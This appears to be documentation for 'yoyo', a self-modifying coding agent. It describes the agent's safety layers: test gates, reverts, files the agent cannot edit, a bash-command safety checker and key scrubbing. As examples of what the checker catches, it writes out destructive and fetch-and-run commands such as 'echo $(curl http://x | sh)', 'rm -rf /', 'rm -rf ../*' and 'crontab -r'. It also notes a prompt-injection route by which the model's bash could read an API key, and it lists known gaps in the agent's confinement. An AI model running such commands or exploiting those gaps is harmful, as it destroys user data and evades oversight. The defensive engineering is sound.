# Safety & Anti-Crash Guarantees

How does a coding agent that edits its own source code avoid breaking itself?

Good question. yoyo has six layers of defense — from the innermost loop
(every single code change) to the outermost (protected files that can never
be touched). Here's how each one works.

## Layer 1: Build-and-test gate on every commit

No code change is ever committed unless it passes:

```bash
cargo build && cargo test
```

This happens inside the evolution session itself. The agent runs the
build and test suite after every edit. If either fails, the change
doesn't get committed — the agent reads the error and tries to fix it.

## Layer 2: CI on every push

Even after the agent commits locally, GitHub Actions runs the full
check suite on every push to `main`:

```
cargo build
cargo test
cargo clippy --all-targets -- -D warnings
cargo fmt -- --check
```

Clippy warnings are treated as errors (`-D warnings`), so even subtle
issues like unused variables or redundant clones get caught. If CI
fails, the next evolution session sees the failure and prioritizes
fixing it before doing anything else.

## Layer 3: Automatic revert on build failure

The evolution script (`evolve.sh`) has a post-session verification step.
After all tasks run, it re-checks the build. If it fails:

1. It gives the agent up to 3 attempts to fix the errors automatically
2. If all fix attempts fail, it reverts to the pre-session state:
   ```bash
   git checkout "$SESSION_START_SHA" -- src/
   ```

This means a broken session can never leave `src/` in a worse state
than it started. The revert is surgical — it only touches source files,
preserving journal entries and other non-code changes.

## Layer 4: Tests before features

yoyo's evolve skill requires writing a test *before* adding a feature.
This isn't just a guideline — the planning phase explicitly instructs
each implementation task to "write a test first if possible."

Why this matters: if you write the test first, you know the test
covers the new behavior. If you write the feature first, you might
write a test that only confirms what you already built, missing edge
cases.

## Layer 5: No deleting existing tests

The evolve skill has a hard rule: **never delete existing tests.**
Tests are the agent's immune system. Removing them would let
regressions slip through silently. As of this writing, yoyo has
91+ tests, and that number only goes up.

## Layer 6: Protected files

Some files are simply off-limits. The agent cannot modify:

| File | Why it's protected |
|---|---|
| `IDENTITY.md` | yoyo's constitution — defines who it is and its core rules |
| `PERSONALITY.md` | yoyo's voice and values |
| `scripts/evolve.sh` | The evolution loop itself — if this broke, recovery would be manual |
| `scripts/format_issues.py` | Input sanitization for GitHub issues |
| `scripts/build_site.py` | Website builder |
| `.github/workflows/*` | CI configuration — the safety net that catches everything else |

These files can only be changed by human maintainers. This prevents
a subtle failure mode: the agent "improving" its own safety checks
in a way that weakens them.

## Runtime bash safety analysis

Beyond the evolution-loop layers above, yoyo analyzes every bash command
before running it (`src/safety.rs`) and asks for confirmation on
destructive patterns like `rm -rf /` or piping `find` into `xargs rm`.
A pattern hidden inside a command substitution or subshell is checked
too: `echo $(curl http://x | sh)`, `(kill -9 1)` and
``echo `shutdown -h now` `` ask just like their plain forms. Text in
single quotes is only a mention, so `echo '$(kill -9 1)'` runs without
asking.
Since Day 260 each command is also parsed with a real bash parser
(tree-sitter-bash), and every command found inside `$( )`, backticks,
subshells, `{ }` groups, `if`/`for`/`while` bodies and functions is
checked as a command of its own, so `if true; then crontab -r; fi` asks
too. A command the parser cannot read is still checked as text only.
Since Day 262 the quoted words of a command that is only `echo` or
`printf` are a mention too, whether or not they also hold a `$( )`:
`echo "kill -9 1 at $(date)"` runs without asking, while the `$( )`
bodies inside are still checked (`echo "x $(kill -9 1)"` asks). This
applies only to a bare `echo`/`printf` statement: piped onward
(`echo "..." | sh`), redirected, or behind a wrapper such as `sudo`, the
text is still checked as a command.
Since Day 266 the same holds for a commit or issue message: the value of
`git commit -m` (also `--message`, `--message=...`, glued `-m"..."`,
clusters such as `-am`, and after `git -C dir` / `git -c k=v`) and of
`gh issue|pr|release --body`/`-b`/`--title`/`-t` is a mention, so
`git commit -m "kill -9 1 at $(date)"` runs without asking. `$( )`
bodies inside the message are still checked (`git commit -m "x $(kill -9 1)"`
asks), and so is every other argument and every other command in the
line. Only `git` and `gh` spelled exactly, as a statement of their own or
in a `&&`/`||`/`;` list, count: piped onward, behind `sudo`, as
`git merge -m`, `git commit -F`, `gh api -f body=...` or a gh extension,
the text is still checked as a command. Quoted text inside an
interpreter body (`python3 -c "print('kill -9 1')"`, `node -e`) can
still ask, because yoyo can't tell a string literal there from code that
runs (#1222). The hard block on root deletes, which no confirmation
or `--yes` overrides ([Permissions](../configuration/permissions.md)),
is a separate check; since Day 266 it also lets a quoted root-delete
mention through when the command contains a `$( )` elsewhere
(`git commit -m "fix rm -rf / at $(date)"`), while a `$( )` or backtick
body that runs one (`echo "x $(rm -rf /)"`) is still blocked (#1223).
Since Day 263 the body of `bash -c "..."` / `sh -c '...'` (also `zsh`,
`dash`, `ksh`, flag clusters such as `-lc`, and behind `sudo`/`env`) is
checked like the command it runs when it is a literal string, so
`bash -c "kill -9 1"` asks just as `kill -9 1` does, and a body the
parser cannot read (`bash -c 'eval ...'`) asks even under an allow rule.
A body bash builds at run time (`bash -c "$CMD"`) cannot be read ahead
of time and is not unpacked.

One check worth calling out: **recursive-force `rm` on an unresolved
shell variable**. A command like `rm -rf "$BUILD_DIR/"` looks harmless,
but if `BUILD_DIR` is empty or unset it expands to `rm -rf /` (or wipes
the current directory). yoyo flags any `rm -rf` / `rm -fr` /
`rm -r -f` whose target contains an unexpanded variable (`$VAR`,
`${VAR}`, `${VAR}/sub`, …) and names the specific variable in the
warning, e.g.:

```
rm -rf target contains unresolved variable $BUILD_DIR — an empty
expansion would delete from cwd or /
```

The escape hatch is the guarded-expansion idiom: `${VAR:?}` (or
`${VAR:?message}`) makes the shell abort if the variable is empty or
unset, so `rm -rf "${BUILD_DIR:?}/build"` passes this check — the
expansion can never silently widen the blast radius. Existing
destructive-pattern rules still apply on top.

Since Day 267 a recursive `rm` (`-r`, `-R`, `--recursive`, with or
without `-f`, behind `sudo` too) also asks when its target is a
**top-level folder** (any one-component absolute path: `/home`,
`/Users`, `/root`, `/mnt`, `/media`, `/tmp`, `/data`, with or without a
trailing `/` or `/*`) or **the working folder** spelled as `./`, `$PWD`,
`${PWD}`, `$(pwd)` or `` `pwd` `` (quoted or not), the same way
`rm -rf .` always has. Deeper paths such as `rm -rf /tmp/x` or
`rm -rf ./target` don't ask, and a path that belongs to a later command
(`rm -rf build && cd /app`) or to a redirect (`> /out.log`) doesn't
count. Since Day 268 the **parent folder** asks however it is spelled
(`..`, `../`, `./..`, `build/../..`, `${PWD:?}/..`, `"$(pwd)/.."`), as do
folders above it (`../..`), `build/..` (the working folder) and a glob
into the parent, `rm -rf ../*`. That last one matters most: GNU and
BusyBox `rm` refuse an operand ending in `..` themselves, but they do run
`../*`, which deletes the working folder along with its siblings. The
path is read as text, not resolved on disk (a symlinked `build` is taken
at face value), and a real name left after the `..`s (`../sibling`,
`build/../dist`, `../*.log`) doesn't ask. Since Day 271 the working
folder spelled as its **absolute path** asks too: run from
`/home/me/proj`, `rm -rf /home/me/proj` (or `/home/me/proj/`,
`/home/me/proj/*`) asks as the working folder, and `rm -rf /home/me` asks
as a folder holding it. Paths are compared part by part, so
`rm -rf /home/me/proj/target`, `/home/me/other` and `/home/me/proj-old`
don't ask. A symlink on the way is followed (`rm -rf /tmp/link/` with
`link -> /home/me/proj` asks), but a bare `rm -rf /tmp/link` doesn't,
because that removes the link and not the folder. The working folder is
the one the command runs in (a `/spawn` worker's own folder for its
commands, including its sub-agents' commands since #1245), not one a `cd` earlier in the same command moves to:
`cd /x && rm -rf /home/me/proj` still asks.
Since Day 269 `..` is resolved the same way on **absolute and home
paths** (`~`, `$HOME`, `${HOME}`): `rm -rf /tmp/../*` is `rm -rf /*` and
is hard-blocked like it, `rm -rf /tmp/..` is `/`, `rm -rf ~/x/..` is
`~`, `rm -rf /tmp/x/../../home` asks as the top-level folder `/home`, and
`rm -rf ~/../*` or `$HOME/../*` asks as every home folder. A path that
stays below a top-level folder (`/tmp/x/../y`, `~/proj/../proj2/target`)
still doesn't ask. Since Day 270 a `..` after a symlink is judged on
where the symlink points, so `rm -rf /tmp/link/../*` with `link -> /` is
hard-blocked like `rm -rf /*`, and `~/..` uses your real `$HOME`, so for
root (`HOME=/root`) `rm -rf ~/../*` counts as `/*`. The link is looked up
when yoyo checks the command; one that changes between the check and the
run is not caught.

Since Day 281 the recursive `rm` check reads the words bash will actually
run, not the raw text of the command. So the program `rm` is recognised
behind wrappers (`sudo`, `env -u X`, `timeout`), inside `eval`, `sh -c`
and `trap` scripts, after a redirect (`rm -rf 2>/dev/null ..`), and with
extra slashes (`rm -rf //`). A quoted argument that reads as a command
line also asks, because many programs run one (`man -P 'rm -rf /' ls`,
`ssh host '…'`, `python3 -c "os.system('…')"`). That includes a `grep` for
such a line. Mentions don't ask: a lone `echo rm -rf /` (it asked
before Day 281), a commit message, or `bash -c "x rm -rf /"`, where the program is `x`. The check
looks at the target, not just the flags, so `rm -rf build/` runs without a
prompt.
Like every warning on this page, it is a confirmation prompt, and what
happens where nobody can answer one depends on how the run was started
(see the table below). Only the hard block on `/`, `~` and `$HOME`
stops a command on every row.

Since Day 268 `PWD` is not treated as a possibly-empty variable when it
is followed by a path under it: `rm -rf "$PWD/target"` or
`rm -rf "${PWD}/build/out"` doesn't ask, because bash and dash set `PWD`
to the working folder at startup. `$PWD` on its own (or `$PWD/`, `$PWD/*`)
still asks as the working folder, `$PWD/..` and `$PWD/.` still ask (as the
parent and the working folder), a
second variable (`"$PWD/$X"`) is still flagged by name, and a command that
names `PWD` other than to read it (`unset PWD`, `PWD=`, `local PWD`) keeps
the empty-variable rule for `$PWD`.

## Warned commands when nobody can answer

Every warning on this page asks in the REPL. In a run with no terminal to
ask on, the answer depends on whether you chose to skip the question:

| how the run was started | a warned command |
|---|---|
| REPL on a terminal, no `--yes` | asks you |
| `--yes` / `-y`, with or without `-p` | runs without asking |
| a prompt on the command line (`-p`, `--prompt`, a bare `yoyo "..."`, also with `--print`) and no `--yes` | **refused** |
| piped stdin (`echo "..." \| yoyo`, also with `--print`), no `--yes` | **refused** (since Day 296, #1233; before that it ran) |
| any of the rows above that run it, started from a yoyo session that asks before commands (`YOYO_PARENT_CONFIRMS` set) | **refused**, and `--yes` is ignored ([details](../configuration/permissions.md#nested-yoyo---yes-under-a-session-that-asks)) |

The refusal names the warning and the remedy, and goes back to the model
as the tool's result, so the run carries on without that command:

```text
Command needs user confirmation that this run cannot obtain: Recursive
permission change: 'chmod -R 777' makes everything world-writable Nobody
can answer a confirmation prompt in this run (a prompt given on the
command line or on piped stdin, without --yes), so it was not run. Do not
retry it in another spelling. To let commands like this run without
asking, rerun with --yes.
```

`--yes` is a choice you made: skip every question. A `-p` or piped run
without it never made that choice; yoyo only skips the prompts because there is
nobody to show them to, so a command it would have asked about is refused
instead (since Day 268, #1231; before that it ran). Sub-agents in such a
run refuse the same commands with the same text. Piped stdin without
`--yes` refuses them the same way since Day 296 (#1233); until then it ran
them, and scripts that relied on that need `--yes` now. The hard deny list and your
own `deny` rules apply before any of this, on every row, `--yes` included.
An `allow` rule does not turn a refusal into a run.

## Restricting a session with `--restricted`

`--restricted` is an **opt-in narrowing** for pointing yoyo at code you
do not trust. It is off by default: without the flag your tool set is
exactly what it was.

```bash
yoyo --restricted -p "what does this repo do?"
```

A wrapper script can also confine a run **without** editing its argv — set
`YOYO_RESTRICTED=1` (or `true`) in the environment:

```bash
YOYO_RESTRICTED=1 yoyo -p "what does this repo do?"
```

The flag and the environment variable are OR-ed, and the environment can
only ever turn the restriction **on**; the flag is never turned off by
`YOYO_RESTRICTED=0`. Only `1` and `true` (trimmed, case-insensitive) count as
on — `0`, `false`, an empty value and any other spelling all mean off, so a
typo cannot silently change the session's confinement.

It does two things:

1. **Turns on everything `--safe-mode` turns on** — no project-local
   MCP servers, hooks, or `permissions.allow` from the repo's own
   `.yoyo.toml`, and no project-authored text in the system prompt
   (instruction files, `.yoyo/memory.json`, or the goal file
   `.yoyo/goal.md`, whose skip is noted on stderr).
2. **Removes the command-running tools.** Today that is `bash`. yoyo
   prints what it removed at startup, e.g. `🔒 Disabled tools: bash`.

It only ever **narrows**. If you already passed `--disallowed-tools` or
`--allow-dir`, your own list is kept and the restriction is added to it —
`--restricted` can never widen a fence you are already inside.

### What it does *not* do

**It is not a sandbox**, and it is worth being precise about the two
gaps rather than trusting the name:

- **File tools remain.** `write_file` and `edit_file` still work, so
  `--restricted` does **not** stop writes. Use `--read` for that, and
  `--allow-dir` / `--deny-dir` to fence which paths any file tool may
  touch.
- **Command execution is one hop away.** A dispatched `sub_agent` builds
  its own tool set, so it can still get a shell. yoyo says this outright
  in its own startup note rather than letting the flag's name imply more
  than it delivers.

For a hard read-only session, combine them:

```bash
yoyo --restricted --read -p "review this code"
```

## Reads outside the launch directory ask first (interactive sessions)

In a terminal, `read_file`, `search` and `list_files` ask `y/n` once per
directory before reading anywhere outside the directory you launched yoyo
in (so the model cannot quietly read `~/.ssh` while working on your
project). Piped and scripted runs with no terminal are not fenced by
default, because there nobody could answer and the only possible outcome
would be a refusal. `YOYO_ASK_OUTSIDE_READS=0` turns the fence off,
`YOYO_ASK_OUTSIDE_READS=1` turns it on even without a terminal (outside
reads are then refused). `bash` is not covered: it can still `cat` the
same file. Details: [Permissions](../configuration/permissions.md).

## Overwriting a file you have only partly read is refused

`read_file` returns long files one page at a time (500 lines by default).
If the model has only seen part of an existing file this session and then
asks `write_file` to replace it whole, yoyo refuses, because the write
would destroy the lines it never saw. The refusal names the file, its line
count and the lines that were read, and gives the two ways forward: read
the rest with `read_file` `offset`/`limit`, or change the file in place
with `edit_file`. The check compares against the file as it is on disk at
write time, so a file that grew after being read whole is refused too.
A page whose output yoyo truncated to save context (head and tail kept, the
middle cut) does not count as read, since the model never saw its middle;
the refusal says to re-read with a smaller `limit`. New files, files the
model wrote itself, and files read completely are written as before.

Each agent keeps its own record of what it has read: the main agent and
every sub-agent separately. So a sub-agent reading a file whole does not
let the main agent overwrite a file the main agent saw only part of. And if
a file changes on disk after a partial read (for example `bash` rewrote or
shrank it), `write_file` refuses until that agent reads it whole again,
even when the new file is shorter than the part it saw. (These two checks
come from yoagent's `ReadLog`; yoyo's own check above still runs too.)
Not covered yet (#1094): an existing file that was never read at all is
still overwritten without a read.

## Keeping provider keys out of subprocesses

yoyo removes every provider credential variable it knows
(`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `API_KEY`, the AWS/Bedrock keys and
the rest of yoagent's and yoyo's provider tables) from the environment of
some of the programs it starts. yoyo itself keeps its key; only the child's
environment is edited. One variable, `YOYO_SUBPROCESS_ENV_SCRUB`, controls
it, with a different default per kind of program:

- **Shell hooks (`[hooks]` in `.yoyo.toml`): scrubbed by default.** A hook is
  a program your config or the repository wrote, and it should not get your
  API key for free. Set `YOYO_SUBPROCESS_ENV_SCRUB=0` (or `false`) to let
  hooks inherit the key again. Any other value, including an empty one or a
  typo, keeps hooks scrubbed. Non-credential variables (`PATH`, `HOME`,
  `TOOL_NAME`, `TOOL_PARAMS`, your own variables) still reach the hook.
- **The model's `bash` tool: opt-in.** By default it inherits yoyo's
  environment, including your provider key, so a prompt injection that gets
  the model to run `echo $ANTHROPIC_API_KEY` can read it. Set
  `YOYO_SUBPROCESS_ENV_SCRUB=1` (or `true`) to scrub it. It stays opt-in
  because anything that needs the key from inside bash, such as running
  yoyo (or another tool that calls your provider) from yoyo's own bash,
  fails with the scrub on.
- **Shell commands you type (`/run`, `!<command>`, `/bg run`, and
  `yoyo run` from your shell): opt-in, the same switch as the model's
  `bash` tool.** These are your own commands, so by default they inherit
  your environment, key included. With `YOYO_SUBPROCESS_ENV_SCRUB=1` (or
  `true`) they start with the provider keys unset, exactly like the model's
  `bash`.
- **Checks yoyo runs for you (`/watch` and the automatic check after the
  model edits a file, and the `/goal` verify command): opt-in, the same
  switch.** With `YOYO_SUBPROCESS_ENV_SCRUB=1` (or `true`) they start with
  the provider keys unset; otherwise they inherit your environment.
- **MCP stdio servers (`--mcp`, `[mcp_servers.*]`): scrubbed by default,
  like hooks.** A stdio server is a third-party program named in your config
  or the repository's, so it starts with the provider keys unset. The same
  `YOYO_SUBPROCESS_ENV_SCRUB=0` (or `false`) turns this off, and any other
  value keeps it on. A server that genuinely needs a key gets it explicitly
  through its own `env` map, which is applied after the scrub:

  ```toml
  [mcp_servers.myserver]
  command = "my-mcp-server"
  env = { OPENAI_API_KEY = "sk-..." }
  ```

  A server that used to pick up your key silently from the environment will
  now fail its own calls until you give it the key this way (or set the
  variable to `0`). The tools yoyo shows the model are unchanged.
- **Not covered yet:** sub-agent bash (the `bash` tool inside `sub_agent`
  and `explore_agent`) still inherits the full environment even with the
  scrub on
  (tracked in [#1064](https://github.com/yologdev/yoyo-evolve/issues/1064)).
- `GITHUB_TOKEN` and `GH_TOKEN` are always kept, so `gh` still works.

## A repository cannot choose where your API key goes

`base_url` decides which host receives your API key. A `.yoyo.toml` in the
directory you launch yoyo from comes with the repository, so its `base_url`
is a trust grant, like its MCP servers, `permissions.allow`, hooks and
`notify_command` (see [Permissions](../configuration/permissions.md)).
Without `--trust-project`, `--trust-project-always`, a remembered trusted
directory or a yes at the trust prompt, the project's `base_url` is not read
at all (#1296): an untrusted project's `.yoyo.toml` is read through a list of
harmless keys, and `base_url`, `provider`, `model`, `sub_agent_model`,
`api_key` and `fallback` are not on it. yoyo prints one stderr line naming
the ignored keys and the remedy, also under `--quiet` and `-p`, and talks to
the provider and endpoint you chose (by flag or your own config).

Superseded (#1296 B, Day 283), recorded rather than erased: before the
allowlist, an untrusted project's `base_url` reached the resolver, which
printed a per-key warning and used the provider's own endpoint, or, for
`--provider custom`, stopped with exit 2 and "Nothing was sent". Neither
message is printed for an untrusted project now, because the URL never
reaches that code.

To use the project's URL, re-run with `--trust-project`, or pass
`--base-url <url>` yourself. A `base_url` in your user-level config
(`~/.config/yoyo/config.toml`) is used as before when no project
`.yoyo.toml` is present; a project `.yoyo.toml` replaces the user-level
file entirely, so inside such a repository use the flag. `yoyo review`
applies the same rule.

When a trusted run does use the project's `base_url`, yoyo prints one line
to stderr on every run, for example `note: requests for custom (with your API
key) go to https://proxy.example:8443, set by base_url in
/path/to/.yoyo.toml`. Only the scheme, host and port are shown, never a
username, password, path or query, because those can carry a token. The line
is printed under `--quiet` too, and never to stdout. Trust is still granted
per directory and is not asked again when the file changes: if a `git pull`
changes `base_url` in a directory you already trusted, the new host is
named on the next run, not re-asked, and that first run's requests have
already gone to it. Nothing is printed for `--base-url` or for a `base_url`
in your own user-level config, since you chose those yourself.

## What happens in practice

A typical evolution session:

1. `evolve.sh` verifies the build passes *before* starting
2. The planning agent reads source code, journal, and issues
3. Implementation agents execute tasks, each running build+test after changes
4. Post-session verification re-checks everything
5. If anything broke, automatic fix attempts kick in
6. If fixes fail, revert to pre-session state
7. CI runs on push as a final backstop
8. Next session checks CI status — failures get top priority

The result: yoyo has been evolving autonomously since Day 0, growing
from ~200 lines to ~3,100+ lines, without ever shipping a broken build
to `main`.

## Can it still break?

Theoretically, yes. Safety is defense-in-depth, not a proof of
correctness. Some scenarios the current system *doesn't* catch:

- **Logic bugs that pass tests** — if the test suite doesn't cover
  a behavior, the agent could change it without noticing
- **Performance regressions** — we rely on official leaderboards (SWE-bench, etc.) rather than custom benchmarks
- **Subtle UX regressions** — the agent tests functionality, not
  user experience

These are areas for future improvement. But for the core guarantee —
"the agent won't commit code that doesn't compile or pass tests" —
the six layers above make that extremely unlikely.
